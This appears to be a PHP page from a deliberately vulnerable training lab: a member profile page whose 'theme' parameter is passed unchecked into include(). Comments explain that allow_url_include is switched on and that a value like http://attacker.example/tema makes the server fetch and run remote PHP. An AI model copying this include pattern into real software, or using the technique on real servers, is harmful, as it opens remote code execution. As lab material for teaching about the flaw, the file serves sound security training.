<?php

declare(strict_types=1);

require_once __DIR__ . '/includes/bootstrap.php';

// Guard: keeps the two URL trees genuinely separated — see the matching
// comment in sqli-lab/app.py.
if (is_safe()) {
    http_response_code(404);
    exit;
}

$theme = $_GET['theme'] ?? 'themes/default';
$pageTitle = t('profile.heading');
$member = [
    'name' => 'Ayu Ramadhani',
    'tag' => '@ayuramadhani',
    'bio' => 'Suka jalan-jalan, motret senja, dan ngoding pas weekend.',
];

require __DIR__ . '/includes/header.php';
?>
<div class="page">
  <h1><?= htmlspecialchars(t('profile.heading')) ?></h1>
  <p class="page-lead"><?= htmlspecialchars(t('profile.lead')) ?></p>

  <form class="theme-form" method="get">
    <label>
      <?= htmlspecialchars(t('profile.themeUrlLabel')) ?>
      <input type="text" name="theme" placeholder="https://contoh.com/tema-saya" value="<?= htmlspecialchars($_GET['theme'] ?? '') ?>">
    </label>
    <button type="submit" class="cta cta-small"><?= htmlspecialchars(t('profile.applyButton')) ?></button>
  </form>

  <p class="theme-presets-label"><?= htmlspecialchars(t('profile.presetsLabel')) ?></p>
  <div class="theme-presets">
    <a href="profile.php?theme=themes/default">Default</a>
    <a href="profile.php?theme=themes/gelap">Gelap</a>
    <a href="profile.php?theme=themes/pastel">Pastel</a>
  </div>

  <div class="profile-render">
<?php
// Intentionally vulnerable: `theme` is passed straight into include() with
// no allowlist and no check that it's even a local path — a bare
// relative value like "themes/default" just resolves the normal way
// PHP resolves any relative include (relative to this script's own
// directory), same mechanism the LFI labs (Bacain/Majalahin/Catatin)
// rely on. Nothing here distinguishes that from a full URL.
//
// By default PHP ships with allow_url_fopen=On but allow_url_include=Off
// — so a URL here would normally just fail with "URL file-access is
// disabled". This lab's php.ini deliberately flips allow_url_include to
// On (see Dockerfile), modelling a real if increasingly rare production
// misconfiguration: a "load your theme from a URL" feature like this one
// is exactly the kind of thing that used to justify turning that flag on
// in the first place, and audits miss it because nothing else in the
// app looks unusual.
//
// With that flag on, ?theme=http://attacker.example/tema (the ".php"
// below gets appended the same way article.php's suffix does in the LFI
// labs — irrelevant as a defense here since the attacker names their own
// hosted file whatever they like) makes this include() fetch that URL's
// content over HTTP and execute it as PHP directly. No local file
// upload, log poisoning, or session trick required first — the payload
// never has to touch this server's filesystem at all, unlike every LFI
// escalation path.
include($theme . '.php');
?>
  </div>
</div>
<?php require __DIR__ . '/includes/footer.php'; ?>
